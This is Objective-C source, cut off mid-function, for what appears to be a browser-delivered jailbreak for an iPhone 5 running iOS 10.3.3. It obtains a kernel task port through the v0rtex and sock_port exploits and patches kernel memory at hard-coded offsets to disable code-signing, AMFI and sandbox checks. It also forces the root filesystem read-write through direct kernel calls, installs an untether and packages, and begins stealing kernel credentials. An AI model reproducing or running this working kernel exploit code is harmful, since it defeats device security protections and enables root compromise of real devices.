#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <sys/stat.h>
#import <spawn.h>
#import <sys/wait.h>
#import <sys/mount.h>
#import <string.h>
#import <stdlib.h>
#import <CommonCrypto/CommonDigest.h>
#include <sys/socket.h>
#include <netinet/in.h>
#import "v0rtex.h"
#import "offsets.h"

extern char **environ;
#define TESSERA_ONE_FILE 0
static int kvread32(task_t, kptr_t, uint32_t *);
static int kvwrite32(task_t, kptr_t, uint32_t);
mach_port_t g_tfp0 = MACH_PORT_NULL;
uint32_t g_my_ucred = 0;
uint32_t g_kernproc = 0;
int tf_kvread32(mach_port_t tp, uint32_t va, uint32_t *out) { return kvread32(tp, va, out); }
int tf_kvwrite32(mach_port_t tp, uint32_t va, uint32_t v) { return kvwrite32(tp, va, v); }
static void tf_mlog(const char *line);
extern mach_port_t sock_port_get_tfp0(kptr_t *);
extern void init_kernel_memory(mach_port_t);
extern uintptr_t find_port(mach_port_name_t port, kptr_t task_self);
extern uintptr_t task_self_addr(void);
extern size_t kread(kptr_t where, void *p, size_t size);
extern size_t kwrite(kptr_t where, const void *p, size_t size);
extern uintptr_t kread_uintptr(kptr_t where);
extern size_t kwrite_uintptr(kptr_t where, uintptr_t v);
extern size_t kwrite_uint32(kptr_t where, uint32_t v);
extern kptr_t kmem_alloc(uint64_t size);
extern kern_return_t IOServiceOpen(mach_port_t service, mach_port_t owning, uint32_t type, mach_port_t *client);
extern mach_port_t IOServiceGetMatchingService(mach_port_t master, void *matching);
extern void *IOServiceMatching(const char *name);
extern kern_return_t IOObjectRelease(mach_port_t object);
extern kern_return_t IOConnectTrap6(mach_port_t connect, uint32_t index,
                                    uintptr_t p1, uintptr_t p2, uintptr_t p3,
                                    uintptr_t p4, uintptr_t p5, uintptr_t p6);
extern const mach_port_t kIOMasterPortDefault;
extern int disconnectx(int, uint32_t, uint32_t);
extern int reboot(int);
extern kptr_t v0rtex_kcall(kptr_t,kptr_t,kptr_t,kptr_t,kptr_t,kptr_t,kptr_t,kptr_t);
extern int g_untar_errors;
extern int g_untar_skip_var;
extern int g_untar_skip_danger;
extern int g_untar_only_danger;
extern int g_untar_skip_boot_links;
extern int g_untar_only_boot_links;
extern int g_untar_fsync_errors;
extern kptr_t g_v0_self_proc;
extern int extract_tgz(const char *archive, const char *dst);
extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t, mach_vm_size_t, mach_vm_address_t, mach_vm_size_t*);
extern kern_return_t mach_vm_write(vm_map_t, mach_vm_address_t, vm_offset_t, mach_msg_type_number_t);

struct item { const char *name; const char *sha256; };
static struct item items[] = {
    { "apt7-lib_0.7.25.3-14_iphoneos-arm.deb",    "b8aaa55d81cce0e30efdcc044d375d583d6294123c99266c89db7a54e37f1ef7" },
    { "apt7-key_0.7.25.3-3_iphoneos-arm.deb",     "5f96dcc9778aea3d5f0a02a035f14426d257c2ffe328984c8226b48ae03b77ff" },
    { "berkeleydb_4.6.21-5_iphoneos-arm.deb",     "6754bcc64405a837c900040420838378d81e9e1df8ea70ae50ed4f91a33d8971" },
    { "apt7_0.7.25.3-9_iphoneos-arm.deb",         "09e9b0dba087ee93385b8591f3d2e0005d78187e95d8633525fd92cf045f69ab" },
    { "com.breakfast.app_1.1.0_iphoneos-arm.deb", "a5c59216c997290d17bbb596525e14694a7b6aef8e3c7d7f25e105191c291f5f" },
    { "com.staturnz.procyon_1.0_iphoneos-arm.deb", "a186d1499a1ef1d04503795922a2e041ab35f67b51f625c9bd47c93d8bcd2614" },
    { "__procyon.tar", "ba35eafc2b3c1dc128b92362f58e4e2d82402f640add880efcc98027948312f4" },
};
#define NITEMS (sizeof(items)/sizeof(items[0]))

static unsigned char *g_data;
static unsigned g_len;

static const char *STAGE0_NAME = "__stage0.tar";
static const char *PROCYON_NAME = "__procyon.tar";
static const char *PROCYON_SHA = "ba35eafc2b3c1dc128b92362f58e4e2d82402f640add880efcc98027948312f4";
static const char *STAGE0_SHA = "77c94f1b56ddfa19b5f575dce196e2b83fc3aff10e9f697b8ffd3740c02f46ca";
static const char *sha_for(const char *name, size_t n)
{
    if (strlen(STAGE0_NAME) == n && memcmp(STAGE0_NAME, name, n) == 0) return STAGE0_SHA;
    if (strlen(PROCYON_NAME) == n && memcmp(PROCYON_NAME, name, n) == 0) return PROCYON_SHA;
    for (unsigned i = 0; i < NITEMS; i++)
        if (strlen(items[i].name) == n && memcmp(items[i].name, name, n) == 0)
            return items[i].sha256;
    return NULL;
}

static int sha256_ok(const unsigned char *p, size_t n, const char *hex)
{
    unsigned char d[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(p, (CC_LONG)n, d);
    char got[CC_SHA256_DIGEST_LENGTH * 2 + 1];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) sprintf(got + i * 2, "%02x", d[i]);
    return strcmp(got, hex) == 0;
}

/* Hash staged files incrementally so the large bootstrap archives never need
   to be mapped into WebContent (or copied into its JavaScript payload blob). */
static int sha256_file_ok(const char *path, const char *hex, off_t *size_out)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -errno;

    CC_SHA256_CTX ctx;
    CC_SHA256_Init(&ctx);
    unsigned char buf[16384];
    off_t total = 0;
    for (;;) {
        ssize_t n = read(fd, buf, sizeof buf);
        if (n < 0) {
            if (errno == EINTR) continue;
            int e = -errno;
            close(fd);
            return e;
        }
        if (n == 0) break;
        CC_SHA256_Update(&ctx, buf, (CC_LONG)n);
        total += (off_t)n;
    }
    if (close(fd) != 0) return -errno;

    unsigned char d[CC_SHA256_DIGEST_LENGTH];
    char got[CC_SHA256_DIGEST_LENGTH * 2 + 1];
    CC_SHA256_Final(d, &ctx);
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++)
        sprintf(got + i * 2, "%02x", d[i]);
    if (size_out) *size_out = total;
    return strcmp(got, hex) == 0;
}

static int write_all(const char *path, const unsigned char *p, size_t n)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) return -errno;
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, p + off, n - off);
        if (w <= 0) { int e = -errno; close(fd); return e; }
        off += (size_t)w;
    }
    if (fsync(fd) != 0) { int e = -errno; close(fd); return e; }
    if (close(fd) != 0) return -errno;
    return 0;
}

static int run(char *const argv[], const char *logpath)
{
    posix_spawn_file_actions_t fa;
    posix_spawn_file_actions_init(&fa);
    if (logpath) {
        posix_spawn_file_actions_addopen(&fa, 1, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
        posix_spawn_file_actions_addopen(&fa, 2, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
    }
    pid_t pid = 0;
    int rc = posix_spawn(&pid, argv[0], &fa, NULL, argv, environ);
    posix_spawn_file_actions_destroy(&fa);
    if (rc != 0) return -rc;
    int st = 0;
    if (waitpid(pid, &st, 0) < 0) return -errno;
    return WIFEXITED(st) ? WEXITSTATUS(st) : 128 + WTERMSIG(st);
}

static uint32_t le32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}


/* --- procyon-compatible kernel patches (iPhone5,1 / 10.3.3) -------------
   Offsets below are procyon's patch table for this exact kernel build
   (xnu-3789.70.16~4, S5L8950X).  They are physical addresses based at
   KERNEL_PHYS_BASE; the kernel is mapped at KERNEL_PHYS_BASE + slide. */
#define KERNEL_PHYS_BASE 0x80001000u
#define P_MOUNT_PATCH 0x801030e2u
#define P_PROC_ENFORCE 0x803fe20cu
#define P_ICHD1 0x80391428u
#define P_ICHD2 0x80437ea0u

static uint32_t kslide_of(kptr_t kbase) { return (uint32_t)(kbase - KERNEL_PHYS_BASE); }
static uint32_t kva_of(kptr_t kbase, uint32_t pa) { return pa + kslide_of(kbase); }

static int kread32(task_t tfp0, kptr_t kbase, uint32_t pa, uint32_t *out)
{
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)kva_of(kbase, pa), 4,
                                              (mach_vm_address_t)out, &got);
    return (kr == KERN_SUCCESS && got == 4) ? 0 : -1;
}

static int kwrite_buf(task_t tfp0, kptr_t kbase, uint32_t pa, const void *buf, unsigned n)
{
    kern_return_t kr = mach_vm_write(tfp0, (mach_vm_address_t)kva_of(kbase, pa),
                                     (vm_offset_t)buf, (mach_msg_type_number_t)n);
    return kr == KERN_SUCCESS ? 0 : -1;
}

static int kwrite8(task_t tfp0, kptr_t kbase, uint32_t pa, uint8_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 1); }
static int kwrite16(task_t tfp0, kptr_t kbase, uint32_t pa, uint16_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 2); }
static int kwrite32(task_t tfp0, kptr_t kbase, uint32_t pa, uint32_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 4); }

/* Runtime kernel VA (already slid) read/write, for data (writable) pages. */
static int kvread32(task_t tfp0, kptr_t va, uint32_t *out)
{
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)va, 4,
                                              (mach_vm_address_t)out, &got);
    return (kr == KERN_SUCCESS && got == 4) ? 0 : -1;
}
static int kvwrite32(task_t tfp0, kptr_t va, uint32_t v)
{
    kern_return_t kr = mach_vm_write(tfp0, (mach_vm_address_t)va, (vm_offset_t)&v, 4);
    return kr == KERN_SUCCESS ? 0 : -1;
}

/* Root mount via our own proc: open("/") -> filedesc -> vnode -> v_mount.
   Offsets from procyon's table for this kernel.  v_mount is vnode+0x84 and
   mnt_flag is mount+0x38 (matches the mount(2) check). */
static kptr_t root_vnode_mount(task_t tfp0, kptr_t *vnode_out)
{
    if (vnode_out) *vnode_out = 0;
    if (!g_v0_self_proc) return 0;
    chdir("/");
    int fd = open("/", O_RDONLY);
    if (fd < 0) return 0;
    uint32_t p_fd = 0, ofiles = 0, fproc = 0, fglob = 0, vnode = 0, vmount = 0;
    int ok = kvread32(tfp0, g_v0_self_proc + 0x9c, &p_fd) == 0 && p_fd &&
             kvread32(tfp0, p_fd + 0x0, &ofiles) == 0 && ofiles &&
             kvread32(tfp0, ofiles + (uint32_t)fd * 4, &fproc) == 0 && fproc &&
             kvread32(tfp0, fproc + 0x8, &fglob) == 0 && fglob &&
             kvread32(tfp0, fglob + 0x28, &vnode) == 0 && vnode &&
             kvread32(tfp0, vnode + 0x84, &vmount) == 0 && vmount;
    close(fd);
    if (!ok) return 0;
    if (vnode_out) *vnode_out = vnode;
    return (kptr_t)vmount;
}

#define MNT_ROOTFS_FLAG 0x4000u

static uint32_t find_mnt_op(task_t tfp0, kptr_t kbase, kptr_t mp)
{
    uint32_t lo = (uint32_t)kbase, hi = (uint32_t)(kbase + 0x02000000u);
    uint32_t op = 0, fn = 0;
    if (kvread32(tfp0, mp + 0x14, &op) == 0 && op >= lo && op < hi &&
        kvread32(tfp0, op, &fn) == 0 && fn >= lo && fn < hi)
        return op;
    for (uint32_t off = 0x10; off < 0x100; off += 4) {
        op = 0; fn = 0;
        if (kvread32(tfp0, mp + off, &op) == 0 && op >= lo && op < hi &&
            kvread32(tfp0, op, &fn) == 0 && fn >= lo && fn < hi)
            return op;
    }
    return 0;
}

static void probe_path(const char *tag, const char *path, int flags, mode_t mode)
{
    errno = 0;
    int fd = open(path, flags, mode);
    int e = errno;
    NSLog(@"TESSERA-PROBE %s %s fd=%d errno=%d", tag, path, fd, e);
    if (fd >= 0) {
        if (flags & O_CREAT) { (void)!write(fd, "x", 1); }
        close(fd);
        if (flags & O_CREAT) unlink(path);
    }
}



static int patch_mount(task_t tfp0, kptr_t kbase)
{
    char l[160];
    uint32_t before = 0, after = 0;
    kread32(tfp0, kbase, P_MOUNT_PATCH, &before);
    int r = kwrite8(tfp0, kbase, P_MOUNT_PATCH + 1, 0xe0);
    kread32(tfp0, kbase, P_MOUNT_PATCH, &after);
    NSLog(@"TESSERA-MOUNTPATCH w=%d before=0x%08x after=0x%08x", r, (unsigned)before, (unsigned)after);
    snprintf(l, sizeof l, "mount patch: write=%d before=0x%08x after=0x%08x",
             r, before, after);
    tf_mlog(l);
    return (r == 0 && ((after >> 8) & 0xffu) == 0xe0u) ? 0 : -1;
}


/* AMFI / cs enforcement patches, same bytes procyon applies at boot. */
#define P_MAPFORIO 0x80cca184u
#define P_PID_CHECK 0x802d8cd4u
#define P_LOCKED_TASK 0x8002a90cu
#define P_SBCALL_DBG 0x80fc2ff4u
#define P_SB_DISABLE 0x80fc28dau
#define P_KCONF_STUB 0x80cd204cu
#define P_RET1_GADGET 0x80016c1fu
#define P_CS_REQUIRE_LV 0x8025f646u
#define P_CSOPS 0x8027f29au
#define P_AMFI_CSFLAGS 0x807ea066u
#define P_AMFI_CRED 0x807ea040u
#define P_AMFI_VNODE_SIG 0x807eaf8cu
#define P_AMFI_ENT 0x807e9a98u
#define P_AMFI_VNODE_EXEC 0x807eb3ccu

static int knop16(task_t tfp0, kptr_t kbase, uint32_t pa, unsigned count)
{
    int bad = 0;
    for (unsigned i = 0; i < count; i++)
        if (kwrite16(tfp0, kbase, pa + i * 2, 0xbf00) != 0) bad++;
    return bad;
}

static int apply_amfi_patches(task_t tfp0, kptr_t kbase)
{
    uint32_t enforce = 0;
    (void)kread32(tfp0, kbase, P_PROC_ENFORCE, &enforce);
    /* Reapply the complete idempotent patch set even when proc_enforce is
       already zero.  A prior interrupted run may have written that first
       word but not the later AMFI/csops sites. */
    static const unsigned char csflags_blob[18] = {
        0x21, 0xf4, 0x7c, 0x51, 0x20, 0x46, 0x41, 0xf0, 0x80,
        0x61, 0x41, 0xf0, 0x0f, 0x01, 0xca, 0xf8, 0x00, 0x10
    };
    int bad = 0;

    bad += kwrite32(tfp0, kbase, P_PROC_ENFORCE, 0) != 0;
    bad += kwrite32(tfp0, kbase, P_ICHD1, 1) != 0;
    bad += kwrite32(tfp0, kbase, P_ICHD2, 1) != 0;
    bad += kwrite32(tfp0, kbase, 0x800844e2u, 0x0b01f04fu) != 0;   /* vm_fault_enter */
    bad += kwrite32(tfp0, kbase, 0x8008b8ecu, 0xbf00bf00u) != 0;   /* vm_map_enter */
    bad += kwrite32(tfp0, kbase, 0x8009199cu, 0xbf00bf00u) != 0;   /* vm_map_protect */
    bad += kwrite16(tfp0, kbase, P_CS_REQUIRE_LV, 0x2000) != 0;
    bad += kwrite32(tfp0, kbase, P_CSOPS, 0xbf00bf00u) != 0;
    bad += kwrite16(tfp0, kbase, P_CSOPS + 4, 0xbf00) != 0;
    bad += kwrite8(tfp0, kbase, P_MOUNT_PATCH + 1, 0xe0) != 0;
    bad += kwrite32(tfp0, kbase, P_MAPFORIO, 0xbf002000u) != 0;
    bad += kwrite32(tfp0, kbase, P_MAPFORIO + 4, 0xbf00bf00u) != 0;
    bad += kwrite32(tfp0, kbase, P_KCONF_STUB, P_RET1_GADGET + kslide_of(kbase)) != 0;
    bad += kwrite32(tfp0, kbase, P_SBCALL_DBG, 0xbf00bf00u) != 0;
    bad += kwrite16(tfp0, kbase, P_PID_CHECK, 0xbf00) != 0;
    bad += kwrite16(tfp0, kbase, P_SB_DISABLE, 0xbf00) != 0;
    bad += kwrite8(tfp0, kbase, P_LOCKED_TASK + 1, 0xe0) != 0;

    bad += kwrite_buf(tfp0, kbase, P_AMFI_CSFLAGS, csflags_blob, sizeof csflags_blob) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_CRED, 2);
    bad += kwrite8(tfp0, kbase, P_AMFI_CRED + 5, 0xe0) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_VNODE_SIG, 10);
    bad += knop16(tfp0, kbase, P_AMFI_ENT, 3);
    bad += kwrite16(tfp0, kbase, P_AMFI_ENT + 6, 0x2001) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_VNODE_EXEC, 6);

    uint32_t a = 0, b = 0;
    kread32(tfp0, kbase, P_AMFI_VNODE_EXEC, &a);
    kread32(tfp0, kbase, P_CSOPS, &b);
    NSLog(@"TESSERA-AMFI bad=%d enforce0=0x%08x exec=0x%08x csops=0x%08x slide=0x%x",
          bad, (unsigned)enforce, (unsigned)a, (unsigned)b,
          (unsigned)kslide_of(kbase));
    return bad;
}

static int remount_rootfs_rw(int force)
{
    struct statfs fs;
    if (statfs("/", &fs) != 0) return -errno;
    if (!force && !(fs.f_flags & MNT_RDONLY)) return 0;
    /* hfs MNT_UPDATE takes a char ** to the device path, not a statfs.
       Passing the statfs returns EFAULT (observed as rw=-14). */
    const char *dev = "/dev/disk0s1s1";
    if (mount("hfs", "/", MNT_UPDATE, &dev) != 0) {
        int e = errno;
        NSLog(@"RM update failed errno=%d dev=%s", e, dev);
        return -e;
    }
    struct statfs after;
    if (statfs("/", &after) == 0) {
        NSLog(@"RM after flags=0x%x ro=%d", after.f_flags, !!(after.f_flags & MNT_RDONLY));
        if (after.f_flags & MNT_RDONLY) return -30;   /* EROFS */
    }
    return 0;
}

static kern_return_t v0_cb(task_t tfp0, kptr_t kbase, void *data)
{
    uint32_t magic = 0;
    mach_vm_size_t outsize = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)kbase, 4,
                                              (mach_vm_address_t)&magic, &outsize);
    NSLog(@"TESSERA-CB tfp0=0x%x kbase=0x%x kr=%d magic=0x%x uid=%d euid=%d payload=%u",
          (unsigned)tfp0, (unsigned)kbase, (int)kr, magic, getuid(), geteuid(), g_len);

    setenv("PATH", "/usr/bin:/bin:/usr/sbin:/sbin", 1);
    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    mkdir(dir, 0755);

    /* Stage 1 never writes kernel text.  On stock the mount bypass the
       untether's text patch performs is the same branch as "MNT_ROOTFS
       clear", which is ordinary writable data.  AMFI is left stock here;
       procyon patches it at the next boot. */
    uint32_t enf = 0;
    int stock = (kread32(tfp0, kbase, P_PROC_ENFORCE, &enf) == 0 && enf != 0);
    NSLog(@"TESSERA-AMFI stock=%d proc_enforce=0x%x (deferred)", stock, (unsigned)enf);

    /* HFS refuses a write-upgrade (EINVAL) on an inconsistent volume unless
       MNT_ROOTFS is set.  Do a real ro -> rw transition: remount ro (allowed
       by the stock check when MNT_RDONLY is requested), then upgrade with
       VROOT cleared so the vfs rootfs check is bypassed while HFS still sees
       the root mount. */
    kptr_t rootvnode = 0;
    kptr_t rootmnt = root_vnode_mount(tfp0, &rootvnode);
    uint32_t vf = 0, mflags = 0;
    int havev = (rootvnode && kvread32(tfp0, rootvnode + 0x2c, &vf) == 0);
    int havem = (rootmnt && kvread32(tfp0, rootmnt + 0x38, &mflags) == 0);
    const char *rdev = "/dev/disk0s1s1";
    if (havem && !(mflags & MNT_RDONLY)) {
        errno = 0;
        int rr = mount("hfs", "/", MNT_UPDATE | MNT_RDONLY, &rdev);
        NSLog(@"TESSERA-REMOUNT ro rc=%d errno=%d", rr, errno);
    }
    if (havev) kvwrite32(tfp0, rootvnode + 0x2c, vf & ~1u);
    errno = 0;
    int rw = mount("hfs", "/", MNT_UPDATE, &rdev);
    int rwe = errno;
    if (havev) kvwrite32(tfp0, rootvnode + 0x2c, vf);
    NSLog(@"TESSERA-REMOUNT rw rc=%d errno=%d vnode=0x%x vf=0x%08x mflags=0x%08x",
          rw, rwe, (unsigned)rootvnode, (unsigned)vf, (unsigned)mflags);
    if (rw != 0) rw = -rwe;

    /* Bypass mount(2) entirely: call the HFS mount op through v0rtex's
       KCALL with MNT_UPDATE set and MNT_ROOTFS intact.  The syscall-only
       rootfs check is what keeps blocking the upgrade. */
    uint32_t mnt_op = find_mnt_op(tfp0, kbase, rootmnt);
    uint32_t hfs_mount = 0;
    if (mnt_op) kvread32(tfp0, mnt_op, &hfs_mount);
    kptr_t vctx = v0rtex_kcall(kva_of(kbase, 0x8011307eu), 1, 0, 0, 0, 0, 0, 0);
    NSLog(@"TESSERA-HFSMOUNT mnt=0x%x op=0x%x fn=0x%x ctx=0x%x flags=0x%08x",
          (unsigned)rootmnt, (unsigned)mnt_op, (unsigned)hfs_mount, (unsigned)vctx,
          (unsigned)mflags);
    if (hfs_mount && vctx) {
        char margs[256];
        memset(margs, 0, sizeof margs);
        *(const char **)margs = "/dev/disk0s1s1";
        uint32_t nf = (mflags | 0x10000u) & ~1u;   /* MNT_UPDATE, clear RDONLY */
        kvwrite32(tfp0, rootmnt + 0x38, nf);
        kptr_t hr = v0rtex_kcall((kptr_t)hfs_mount, (kptr_t)rootmnt, 0,
                                 (kptr_t)margs, vctx, 0, 0, 0);
        uint32_t post = (hr == 0) ? (mflags & ~0x10000u & ~1u) : mflags;
        kvwrite32(tfp0, rootmnt + 0x38, post);
        NSLog(@"TESSERA-HFSMOUNT r=%d post=0x%08x", (int)hr, (unsigned)post);
        probe_path("hfsm-write", "/usr/.tessera-probe",
                   O_CREAT | O_WRONLY | O_TRUNC, 0644);
    }
    probe_path("write-root2", "/.tessera-probe", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    probe_path("write-usr2", "/usr/.tessera-probe", O_CREAT | O_WRONLY | O_TRUNC, 0644);

    /* Never touch the payload tars unless the rootfs really accepts writes:
       extracting only the /var half of procyon disables SpringBoard and
       leaves the device headless. */
    if (stock) {
        errno = 0;
        int wfd = open("/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
        int werr = errno;
        if (wfd >= 0) { close(wfd); unlink("/usr/.tessera-w"); }
        NSLog(@"TESSERA-ROOTFS-WRITE fd=%d errno=%d", wfd, werr);
        if (wfd < 0) {
            NSLog(@"TESSERA-STAGE1-SKIP rootfs read-only; nothing extracted");
            return KERN_SUCCESS;
        }
    }
    NSLog(@"TESSERA-ROOTFS rw=%d dpkg=%d procyon=%d", rw,
          access("/usr/bin/dpkg", X_OK), access("/var/root/procyon/stage3.bin", F_OK));
    probe_path("write-root", "/.tessera-probe", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    probe_path("write-usr", "/usr/.tessera-probe", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    probe_path("write-varroot", "/var/root/.tessera-probe", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    probe_path("read-procyon", "/var/root/procyon/stage3.bin", O_RDONLY, 0);
    probe_path("read-dpkg", "/usr/bin/dpkg", O_RDONLY, 0);

    if (!g_data || g_len < 8) { NSLog(@"TESSERA-FAIL empty payload"); return KERN_FAILURE; }

    char payload_path[560];
    snprintf(payload_path, sizeof payload_path, "%s/payload.bin", dir);
    NSLog(@"TESSERA-PAYLOAD write %u r=%d", g_len, write_all(payload_path, g_data, g_len));

    char paths[NITEMS][640];
    char stage0_path[640] = {0};
    char procyon_path[640] = {0};
    int npaths = 0;
    /* The tar is far too big for the WebContent payload path (the page dies
       around PAYLOAD at 6.2 MB).  It is staged over AFC in /var/mobile/Media
       instead; use it directly and skip the in-page blob entirely. */
    if (access("/var/mobile/Media/__procyon.tar", R_OK) == 0) {
        snprintf(procyon_path, sizeof procyon_path, "%s", "/var/mobile/Media/__procyon.tar");
        NSLog(@"TESSERA-PROCYON staged tar");
    }
    size_t off = 0;
    if (!procyon_path[0]) while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (off + nl + 4 > g_len || nl == 0 || nl > 200) { NSLog(@"TESSERA-FAIL bad name len %u", nl); break; }
        char name[201]; memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) { NSLog(@"TESSERA-FAIL bad data len for %s", name); break; }
        const unsigned char *body = g_data + off; off += dl;
        const char *sha = sha_for(name, nl);
        if (!sha) { NSLog(@"TESSERA-FAIL unknown %s", name); continue; }
        if (!sha256_ok(body, dl, sha)) { NSLog(@"TESSERA-FAIL sha %s", name); continue; }
        if (strncmp(name, "com.staturnz.procyon", 20) == 0 &&
            access("/var/root/procyon/stage3.bin", F_OK) == 0) {
            NSLog(@"TESSERA-SKIP procyon (untether already staged)");
            continue;
        }
        if (strcmp(name, PROCYON_NAME) == 0) {
            snprintf(procyon_path, sizeof procyon_path, "%s/%s", dir, name);
            int wr = write_all(procyon_path, body, dl);
            NSLog(@"TESSERA-PROCYON file n=%u r=%d", dl, wr);
            if (wr != 0) procyon_path[0] = 0;
            continue;
        }
        if (strcmp(name, STAGE0_NAME) == 0) {
            snprintf(stage0_path, sizeof stage0_path, "%s/%s", dir, name);
            int wr = write_all(stage0_path, body, dl);
            NSLog(@"TESSERA-STAGE0 file n=%u r=%d", dl, wr);
            if (wr != 0) stage0_path[0] = 0;
            continue;
        }
        if (npaths >= (int)NITEMS) break;
        snprintf(paths[npaths], sizeof paths[npaths], "%s/%s", dir, name);
        int wr = write_all(paths[npaths], body, dl);
        NSLog(@"TESSERA-DEB %s n=%u r=%d", name, dl, wr);
        if (wr == 0) npaths++;
    }

    const char *xdst = "/";
    if (procyon_path[0] && access("/var/root/procyon/stage3.bin", F_OK) != 0) {
        int er = extract_tgz(procyon_path, xdst);
        NSLog(@"TESSERA-STAGE1 extract rc=%d errs=%d procyon=%d loader=%d",
              er, g_untar_errors, access("/var/root/procyon/stage3.bin", F_OK),
              access("/usr/libexec/wifiFirmwareLoaderLegacy", F_OK));
        probe_path("post-procyon", "/var/root/procyon/stage3.bin", O_RDONLY, 0);
    }

    if (stage0_path[0] && (access("/usr/bin/dpkg", X_OK) != 0 ||
        access("/var/tmp/tessera/force-stage0", F_OK) == 0)) {
        NSLog(@"TESSERA-STAGE0 extract start");
        int er = extract_tgz(stage0_path, xdst);
        NSLog(@"TESSERA-STAGE0 extract rc=%d errs=%d dpkg=%d", er, g_untar_errors,
              access("/usr/bin/dpkg", X_OK));
        probe_path("post-dpkg", "/usr/bin/dpkg", O_RDONLY, 0);
    } else {
        NSLog(@"TESSERA-STAGE0 skipped (dpkg=%d)", access("/usr/bin/dpkg", X_OK));
    }

    if (stock) {
        /* AMFI is still enforced: exec'ing dpkg would be denied.  Stage 1
           only needs the untether on disk; procyon patches AMFI at boot. */
        if (access("/var/root/procyon/stage3.bin", F_OK) == 0)
            NSLog(@"TESSERA-STAGE1-REBOOT untether staged (stock AMFI); reboot, then run again");
        else
            NSLog(@"TESSERA-STAGE1-FAIL untether missing");
        return KERN_SUCCESS;
    }

    if (access("/usr/bin/dpkg", X_OK) != 0) {
        if (access("/var/root/procyon/stage3.bin", F_OK) == 0)
            NSLog(@"TESSERA-STAGE1-REBOOT untether staged; reboot, then run again");
        else
            NSLog(@"TESSERA-STAGE1-FAIL untether missing");
        return KERN_SUCCESS;
    }

    if (npaths == 0) { NSLog(@"TESSERA-FAIL no verified debs"); return KERN_FAILURE; }

    char logp[560];
    snprintf(logp, sizeof logp, "%s/install.log", dir);
    unlink(logp);
    char *argv[16];
    int n = 0;
    argv[n++] = "/usr/bin/dpkg"; argv[n++] = "-i";
    argv[n++] = "--force-confdef"; argv[n++] = "--force-confold"; argv[n++] = "--force-depends";
    for (int i = 0; i < npaths; i++) argv[n++] = paths[i];
    argv[n] = NULL;

    int st = -1;
    for (int attempt = 1; attempt <= 3; attempt++) {
        st = run(argv, logp);
        NSLog(@"TESSERA-DPKG attempt %d status=%d", attempt, st);
        if (st == 0) break;
        sleep(2);
    }

    const char *src = "deb http://apps.nnx.fyi/repo/ ./\n";
    mkdir("/etc/apt/sources.list.d", 0755);
    int fd = open("/etc/apt/sources.list.d/breakfast.list", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) { (void)!write(fd, src, strlen(src)); close(fd); }

    NSLog(@"TESSERA-DONE dpkg=%d apt=%d breakfast=%d", st,
          access("/usr/bin/apt-get", X_OK),
          access("/Applications/Breakfast.app/Breakfast", X_OK));
    return st == 0 ? KERN_SUCCESS : KERN_FAILURE;
}

/* sock_port exploit entry (test): expect tfp0 + kbase, then a kernel read */
__attribute__((visibility("default")))
int tessera_sockport(void)
{
    kptr_t kb = 0;
    NSLog(@"TESSERA-SOCKPORT start");
    mach_port_t tp = sock_port_get_tfp0(&kb);
    NSLog(@"TESSERA-SOCKPORT tfp0=0x%x kbase=0x%x", (unsigned)tp, (unsigned)kb);
    if (tp == MACH_PORT_NULL) return 0x60;
    init_kernel_memory(tp);
    uint32_t magic = 0;
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tp, (mach_vm_address_t)kb, 4,
                                              (mach_vm_address_t)&magic, &got);
    NSLog(@"TESSERA-SOCKPORT kr=%d magic=0x%x got=%u", (int)kr, magic, (unsigned)got);
    return 0x61;
}

/* Mount + credentials via sock_port's tfp0 (no v0rtex) */
extern uintptr_t task_self_addr(void);
__attribute__((visibility("default")))
int tessera_spmount(void)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    NSLog(@"TESSERA-SPMOUNT tfp0=0x%x kbase=0x%x", (unsigned)tp, (unsigned)kb);
    if (tp == MACH_PORT_NULL) return 0x70;
    init_kernel_memory(tp);

    /* steal the kernel credentials (root + kernel label) the safe way:
       walk kernel_task's task list and match our pid.  No UAF state. */
    uint32_t ktask = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);            /* kernel_task global */
    uint32_t mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    uint32_t t = ktask;
    int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;       /* task->tasks.next */
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
